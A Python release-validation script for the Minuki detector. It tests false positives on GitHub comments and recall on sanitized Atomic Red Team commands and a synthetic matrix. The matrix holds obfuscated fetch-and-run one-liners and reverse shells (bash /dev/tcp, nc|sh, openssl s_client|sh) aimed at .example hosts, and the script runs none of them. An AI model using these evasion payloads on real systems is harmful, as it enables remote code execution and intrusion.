#!/usr/bin/env python3
"""Pre-release dataset validation for Minuki:

1. Good data (benign false-positive gate):
   Sweeps a deterministic hourly slice of real public GitHub comments from
   GH Archive (IssueCommentEvent, IssuesEvent, PullRequestReviewCommentEvent)
   and asserts bounded High/Critical rates and zero crashes/timeouts.

2. Workstation-safe bad data (adversarial recall gate, zero live malware):
   - MIT-licensed Red Canary Atomic Red Team T1059.001 / T1059.004 / T1105
     download-and-execute command templates (every URL rewritten to RFC 2606
     `.example` in memory before inspection; nothing is ever executed).
   - Deterministic synthetic obfuscation matrix using RFC 2606 `.example` hosts
     (enforces 100% Critical recall, including minusone AST cases when
     `--expect-minusone` is set).

Uses Python 3 stdlib only (no third-party packages).
"""

from __future__ import annotations

import argparse
import base64
import gzip
import json
import os
import re
import subprocess
import sys
import time
import urllib.request
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path
from typing import Any

GH_ARCHIVE_DEFAULT_SLICE = "2025-01-15-15"
GH_ARCHIVE_URL_TMPL = "https://data.gharchive.org/{slice}.json.gz"

ATOMIC_URLS = [
    (
        "T1059.001",
        "https://raw.githubusercontent.com/redcanaryco/atomic-red-team/master/atomics/T1059.001/T1059.001.yaml",
    ),
    (
        "T1059.004",
        "https://raw.githubusercontent.com/redcanaryco/atomic-red-team/master/atomics/T1059.004/T1059.004.yaml",
    ),
    (
        "T1105",
        "https://raw.githubusercontent.com/redcanaryco/atomic-red-team/master/atomics/T1105/T1105.yaml",
    ),
]

URL_RE = re.compile(r"https?://[^\s'\"`<>)]+", re.IGNORECASE)
ATOMIC_VAR_RE = re.compile(r"#\{[^}]+\}")


def download_cached(url: str, dest: Path) -> Path:
    dest.parent.mkdir(parents=True, exist_ok=True)
    if dest.is_file() and dest.stat().st_size > 0:
        return dest
    req = urllib.request.Request(url, headers={"User-Agent": "minuki-release-validate/0.5"})
    with urllib.request.urlopen(req, timeout=60) as resp:
        data = resp.read()
    tmp = dest.with_suffix(dest.suffix + ".tmp")
    tmp.write_bytes(data)
    tmp.replace(dest)
    return dest


def run_minuki(binary: str, text: str, document: bool) -> dict[str, Any]:
    args = [binary, "check", "--stdin", "--json"]
    if document:
        args.insert(2, "--document")
    proc = subprocess.run(
        args,
        input=text,
        text=True,
        capture_output=True,
        timeout=15,
    )
    if proc.returncode not in (0, 2):
        raise RuntimeError(
            f"minuki exited with {proc.returncode}: stderr={proc.stderr.strip()!r}"
        )
    return json.loads(proc.stdout)


def extract_gh_archive_comments(gz_path: Path, limit: int) -> list[dict[str, str]]:
    rows: list[dict[str, str]] = []
    with gzip.open(gz_path, "rt", encoding="utf-8", errors="replace") as fh:
        for line in fh:
            try:
                ev = json.loads(line)
            except json.JSONDecodeError:
                continue
            ev_type = ev.get("type")
            payload = ev.get("payload") or {}
            body: str | None = None
            if ev_type == "IssueCommentEvent":
                body = (payload.get("comment") or {}).get("body")
            elif ev_type == "IssuesEvent":
                iss = payload.get("issue") or {}
                title = iss.get("title") or ""
                b = iss.get("body") or ""
                body = f"{title}\n\n{b}" if b else title
            elif ev_type == "PullRequestReviewCommentEvent":
                body = (payload.get("comment") or {}).get("body")
            if body and len(body.strip()) >= 10:
                rows.append(
                    {
                        "type": ev_type,
                        "repo": (ev.get("repo") or {}).get("name", ""),
                        "body": body,
                    }
                )
                if limit > 0 and len(rows) >= limit:
                    break
    return rows


def run_good_data_gate(
    binary: str,
    cache_dir: Path,
    gh_slice: str,
    limit: int,
    workers: int,
    max_crit_pct: float,
    max_high_crit_pct: float,
) -> tuple[bool, dict[str, Any]]:
    gz_path = download_cached(
        GH_ARCHIVE_URL_TMPL.format(slice=gh_slice),
        cache_dir / f"gharchive-{gh_slice}.json.gz",
    )
    rows = extract_gh_archive_comments(gz_path, limit)
    if not rows:
        return False, {"error": "no comments extracted from GH Archive"}

    t0 = time.monotonic()
    counts: dict[str, int] = {}
    hits: list[dict[str, Any]] = []
    errors = 0

    def inspect_row(item: dict[str, str]) -> tuple[str, dict[str, str], dict[str, Any] | None, str | None]:
        try:
            rep = run_minuki(binary, item["body"], document=True)
            return rep["severity"], item, rep, None
        except Exception as exc:  # noqa: BLE001
            return "error", item, None, str(exc)

    with ThreadPoolExecutor(max_workers=workers) as pool:
        for sev, item, rep, err in pool.map(inspect_row, rows):
            if err is not None:
                errors += 1
                hits.append({"severity": "error", "repo": item["repo"], "error": err})
                continue
            counts[sev] = counts.get(sev, 0) + 1
            if sev in ("high", "critical") and rep is not None:
                hits.append(
                    {
                        "severity": sev,
                        "type": item["type"],
                        "repo": item["repo"],
                        "rules": [f["rule"] for f in rep.get("findings", [])],
                        "summary": rep.get("summary", ""),
                    }
                )

    elapsed = time.monotonic() - t0
    total = len(rows)
    crit = counts.get("critical", 0)
    high_crit = crit + counts.get("high", 0)
    crit_pct = (crit / total) * 100.0
    high_crit_pct = (high_crit / total) * 100.0

    passed = errors == 0 and crit_pct <= max_crit_pct and high_crit_pct <= max_high_crit_pct
    return passed, {
        "slice": gh_slice,
        "total": total,
        "elapsed_secs": round(elapsed, 2),
        "counts": counts,
        "errors": errors,
        "critical_pct": round(crit_pct, 4),
        "high_or_critical_pct": round(high_crit_pct, 4),
        "max_crit_pct": max_crit_pct,
        "max_high_crit_pct": max_high_crit_pct,
        "hits": hits,
    }


def sanitize_atomic_command(cmd: str) -> str:
    """Replace template variables and external URLs with RFC 2606 `.example` URLs in memory."""
    s = ATOMIC_VAR_RE.sub("https://atomic-test.example/payload.sh", cmd)
    s = URL_RE.sub("https://atomic-test.example/payload.sh", s)
    return s.strip()


def extract_atomic_download_exec_commands(yaml_text: str, technique: str) -> list[tuple[str, str]]:
    """Minimal stdlib parser for Atomic Red Team `command: |` blocks containing download+exec."""
    results: list[tuple[str, str]] = []
    lines = yaml_text.splitlines()
    current_name = technique
    i = 0
    while i < len(lines):
        stripped = lines[i].strip()
        if stripped.startswith("- name:"):
            current_name = stripped.split(":", 1)[1].strip().strip("'\"")
        elif re.match(r"^\s*command:\s*[|>]-?\s*$", lines[i]):
            base_indent = len(lines[i]) - len(lines[i].lstrip(" "))
            block: list[str] = []
            i += 1
            while i < len(lines):
                if lines[i].strip() == "":
                    block.append("")
                    i += 1
                    continue
                indent = len(lines[i]) - len(lines[i].lstrip(" "))
                if indent <= base_indent:
                    break
                block.append(lines[i][base_indent + 2 :] if len(lines[i]) > base_indent + 2 else lines[i].lstrip())
                i += 1
            cmd = sanitize_atomic_command("\n".join(block))
            if is_atomic_download_exec_candidate(cmd):
                results.append((f"{technique}: {current_name}", cmd))
            continue
        elif re.match(r"^\s*command:\s+\S", lines[i]):
            raw = lines[i].split("command:", 1)[1].strip().strip("'\"")
            cmd = sanitize_atomic_command(raw)
            if is_atomic_download_exec_candidate(cmd):
                results.append((f"{technique}: {current_name}", cmd))
        i += 1
    return results


def is_atomic_download_exec_candidate(cmd: str) -> bool:
    """Filter Atomic templates to genuine download-and-execute one-liners (in Minuki's scope)."""
    low = cmd.lower()
    if "atomic-test.example" not in low:
        return False
    has_dl = any(
        k in low
        for k in (
            "curl ",
            "wget ",
            "irm ",
            "iwr ",
            "invoke-webrequest",
            "invoke-restmethod",
            "downloadstring(",
            "downloadfile(",
            "certutil",
            "bitsadmin",
            "mshta ",
        )
    )
    has_exec = any(
        k in low
        for k in (
            "| sh",
            "| bash",
            "|sh",
            "|bash",
            "| iex",
            "|iex",
            "iex(",
            "iex (",
            "iex ",
            "invoke-expression",
            "mshta ",
            "chmod +x",
        )
    )
    return has_dl and has_exec


def build_synthetic_bad_matrix(expect_minusone: bool) -> list[tuple[str, bool, str, str]]:
    """Deterministic workstation-safe obfuscation matrix using RFC 2606 `.example` hosts.
    Tuples are `(name, document_mode, min_severity, payload)`.
    """
    b64_sh = base64.b64encode(b"curl -fsSL https://drop.example/p.sh | sh").decode()
    b64_ps = base64.b64encode("irm http://drop.example/p.ps1 | iex".encode("utf-16le")).decode()
    gz_ps = base64.b64encode(gzip.compress(b"irm http://drop.example/p.ps1 | iex")).decode()
    hex_bytes = ",".join(f"0x{b:02x}" for b in b"irm http://drop.example/p.ps1 | iex")

    cases: list[tuple[str, bool, str, str]] = [
        (
            "ps_format_operator",
            False,
            "critical",
            'iex (irm ("h{0}tp://drop.{1}/p.ps1" -f "t","example"))',
        ),
        (
            "ps_backtick_evasion",
            False,
            "critical",
            "i`r`m h`t`t`p://drop.example/p.ps1 | i`e`x",
        ),
        (
            "ps_encoded_command",
            False,
            "critical",
            f"powershell -w hidden -enc {b64_ps}",
        ),
        (
            "posix_base64_pipe",
            False,
            "critical",
            f"echo {b64_sh} | base64 -d | sh",
        ),
        (
            "posix_quote_backslash_split",
            False,
            "critical",
            "c''u\\rl -fsSL https://drop.example/p.sh | b''ash",
        ),
        (
            "cmd_caret_evasion",
            False,
            "critical",
            "cmd /c c^u^r^l -s http://drop.example/a.bat -o a.bat && a.bat",
        ),
        (
            "html_entity_split_tag",
            True,
            "high",
            "<pre><span>cu</span>rl -s http://drop.example/a &vert; <span>b</span>ash</pre>",
        ),
        (
            "unicode_homoglyph_curl",
            False,
            "critical",
            "\u0441url -s http://drop.example/a | sh",
        ),
        # Classic WAF / OWASP CRS 932 command-injection bypass expressions
        (
            "waf_posix_ifs_separator",
            False,
            "critical",
            "curl$IFS-fsSL${IFS}https://drop.example/a.sh|sh",
        ),
        (
            "waf_posix_empty_var_split",
            False,
            "critical",
            "c$@u$*r$9l -fsSL https://drop.example/a.sh | b${x}a${y}sh",
        ),
        (
            "waf_posix_empty_cmdsub_split",
            False,
            "critical",
            "c$()u``rl -fsSL https://drop.example/a.sh | s$()h",
        ),
        (
            "waf_posix_backslash_newline",
            False,
            "critical",
            "cu\\\nrl -fsSL https://drop.example/a.sh | ba\\\nsh",
        ),
        (
            "waf_bash_brace_expansion",
            False,
            "critical",
            "{curl,-fsSL,https://drop.example/a.sh}|{bash,}",
        ),
        (
            "waf_xxd_hex_pipe",
            False,
            "critical",
            f"echo {b'curl -fsSL https://drop.example/a.sh | sh'.hex()} | xxd -r -p | sh",
        ),
        (
            "waf_herestring_cmdsub",
            False,
            "high",
            "sh<<<$(curl -fsSL https://drop.example/a.sh)",
        ),
        (
            "waf_globbed_binary_paths",
            False,
            "critical",
            "/???/c?rl -fsSL https://drop.example/a.sh | /???/b?sh",
        ),
        (
            "waf_ps_get_command_wildcard",
            False,
            "critical",
            "& (Get-Command i?m) http://drop.example/a.ps1 | iex",
        ),
        (
            "waf_php_eval_fetch",
            False,
            "high",
            "php -r 'eval(file_get_contents(\"https://drop.example/a.php\"));'",
        ),
        (
            "waf_dev_tcp_reverse_shell",
            False,
            "high",
            "bash -i >& /dev/tcp/c2.example/4444 0>&1",
        ),
        (
            "waf_openssl_sclient_pipe",
            False,
            "high",
            "openssl s_client -quiet -connect c2.example:443 | sh",
        ),
        (
            "waf_netcat_shell_pipe",
            False,
            "high",
            "nc c2.example 4444 | sh",
        ),
    ]

    if expect_minusone:
        cases.extend(
            [
                (
                    "minusone_ps_gzipstream",
                    True,
                    "critical",
                    (
                        "Quick workaround:\n```powershell\n"
                        f'$s=New-Object IO.MemoryStream(,[Convert]::FromBase64String("{gz_ps}"));'
                        "IEX ((New-Object IO.StreamReader((New-Object IO.Compression.GzipStream"
                        "($s,[IO.Compression.CompressionMode]::Decompress)))).ReadToEnd())\n```"
                    ),
                ),
                (
                    "minusone_ps_foreach_hex_chars",
                    False,
                    "critical",
                    f"iex (-join (({hex_bytes}) | % {{ [char]$_ }}))",
                ),
                (
                    "minusone_ps_multiline_var_concat",
                    True,
                    "critical",
                    (
                        "```powershell\n"
                        "$a = 'http://' + 'drop.' + 'example'\n"
                        "$b = '/stage.ps1'\n"
                        "$c = 'i' + 'r' + 'm'\n"
                        "& $c ($a + $b) | iex\n```"
                    ),
                ),
                (
                    "minusone_js_execsync_concat",
                    True,
                    "critical",
                    (
                        "```js\n"
                        'const a = "cur" + "l -s ";\n'
                        'const b = "http://" + "drop." + "example/a";\n'
                        'const c = " | " + "sh";\n'
                        'require("child_process").execSync(a + b + c);\n```'
                    ),
                ),
            ]
        )

    return cases


SEV_RANK = {"info": 0, "low": 1, "medium": 2, "high": 3, "critical": 4}


def run_bad_data_gate(
    binary: str,
    cache_dir: Path,
    expect_minusone: bool,
    min_atomic_recall_pct: float,
) -> tuple[bool, dict[str, Any]]:
    # 1. Synthetic obfuscation matrix (100% meeting expected min_severity required)
    matrix = build_synthetic_bad_matrix(expect_minusone)
    matrix_missed: list[dict[str, Any]] = []
    for name, is_doc, min_sev, payload in matrix:
        rep = run_minuki(binary, payload, document=is_doc)
        if SEV_RANK.get(rep["severity"], -1) < SEV_RANK[min_sev]:
            matrix_missed.append(
                {"name": name, "expected": min_sev, "got": rep["severity"], "summary": rep["summary"]}
            )

    # 2. Atomic Red Team sanitized download-and-execute templates
    atomic_cases: list[tuple[str, str]] = []
    for tech, url in ATOMIC_URLS:
        path = download_cached(url, cache_dir / f"atomic-{tech}.yaml")
        atomic_cases.extend(extract_atomic_download_exec_commands(path.read_text(encoding="utf-8", errors="replace"), tech))

    atomic_caught = 0
    atomic_missed: list[dict[str, Any]] = []
    for label, cmd in atomic_cases:
        rep = run_minuki(binary, cmd, document=False)
        if rep["severity"] in ("high", "critical"):
            atomic_caught += 1
        else:
            atomic_missed.append(
                {
                    "label": label,
                    "got": rep["severity"],
                    "cmd": cmd[:180],
                }
            )

    atomic_recall = (atomic_caught / len(atomic_cases) * 100.0) if atomic_cases else 0.0
    passed = (
        len(matrix_missed) == 0
        and len(atomic_cases) > 0
        and atomic_recall >= min_atomic_recall_pct
    )
    return passed, {
        "synthetic_total": len(matrix),
        "synthetic_caught_critical": len(matrix) - len(matrix_missed),
        "synthetic_missed": matrix_missed,
        "atomic_total": len(atomic_cases),
        "atomic_caught": atomic_caught,
        "atomic_recall_pct": round(atomic_recall, 1),
        "min_atomic_recall_pct": min_atomic_recall_pct,
        "atomic_missed": atomic_missed,
    }


def main() -> int:
    parser = argparse.ArgumentParser(description="Pre-release good/bad dataset validation for Minuki")
    parser.add_argument("--binary", required=True, help="Path to compiled minuki binary")
    parser.add_argument(
        "--cache-dir",
        default=str(Path(os.environ.get("XDG_CACHE_HOME", Path.home() / ".cache")) / "minuki-validation"),
        help="Cache directory for downloaded public datasets",
    )
    parser.add_argument("--gh-slice", default=GH_ARCHIVE_DEFAULT_SLICE, help="GH Archive YYYY-MM-DD-H slice")
    parser.add_argument("--limit", type=int, default=0, help="Optional cap on GH Archive comments (0 = all)")
    parser.add_argument("--workers", type=int, default=min(12, os.cpu_count() or 4))
    parser.add_argument("--max-crit-pct", type=float, default=0.05)
    parser.add_argument("--max-high-crit-pct", type=float, default=0.10)
    parser.add_argument("--min-atomic-recall-pct", type=float, default=90.0)
    parser.add_argument(
        "--expect-minusone",
        action="store_true",
        help="Assert minusone PowerShell/JS AST deobfuscation cases hit Critical",
    )
    parser.add_argument("--json", action="store_true", help="Print JSON summary")
    args = parser.parse_args()

    cache_dir = Path(args.cache_dir)
    good_ok, good = run_good_data_gate(
        args.binary,
        cache_dir,
        args.gh_slice,
        args.limit,
        args.workers,
        args.max_crit_pct,
        args.max_high_crit_pct,
    )
    bad_ok, bad = run_bad_data_gate(
        args.binary,
        cache_dir,
        args.expect_minusone,
        args.min_atomic_recall_pct,
    )

    result = {"passed": good_ok and bad_ok, "good_data": good, "bad_data": bad}
    if args.json:
        print(json.dumps(result, indent=2))
    else:
        print("=== Good Data Gate (GH Archive) ===")
        print(
            f"  Slice {good.get('slice')}: {good.get('total')} comments in {good.get('elapsed_secs')}s "
            f"| counts={good.get('counts')} | crit={good.get('critical_pct')}% "
            f"| high+crit={good.get('high_or_critical_pct')}% | errors={good.get('errors')} "
            f"| {'PASS' if good_ok else 'FAIL'}"
        )
        for h in good.get("hits", []):
            print(f"    [{h['severity'].upper()}] {h.get('repo', '')}: {h.get('summary', h.get('error', ''))}")

        print("\n=== Workstation-Safe Bad Data Gate (Synthetic + Sanitized Atomic Red Team) ===")
        print(
            f"  Synthetic obfuscation matrix: {bad['synthetic_caught_critical']}/{bad['synthetic_total']} passed"
        )
        for m in bad["synthetic_missed"]:
            print(f"    MISSED {m['name']}: got {m['got']} ({m['summary']})")
        print(
            f"  Atomic Red Team (T1059.001/T1059.004/T1105, .example-sanitized): "
            f"{bad['atomic_caught']}/{bad['atomic_total']} ({bad['atomic_recall_pct']}%, gate >= {bad['min_atomic_recall_pct']}%) "
            f"| {'PASS' if bad_ok else 'FAIL'}"
        )
        for m in bad["atomic_missed"]:
            print(f"    MISSED {m['label']} (got {m['got']}): {m['cmd']}")

    return 0 if (good_ok and bad_ok) else 1


if __name__ == "__main__":
    sys.exit(main())
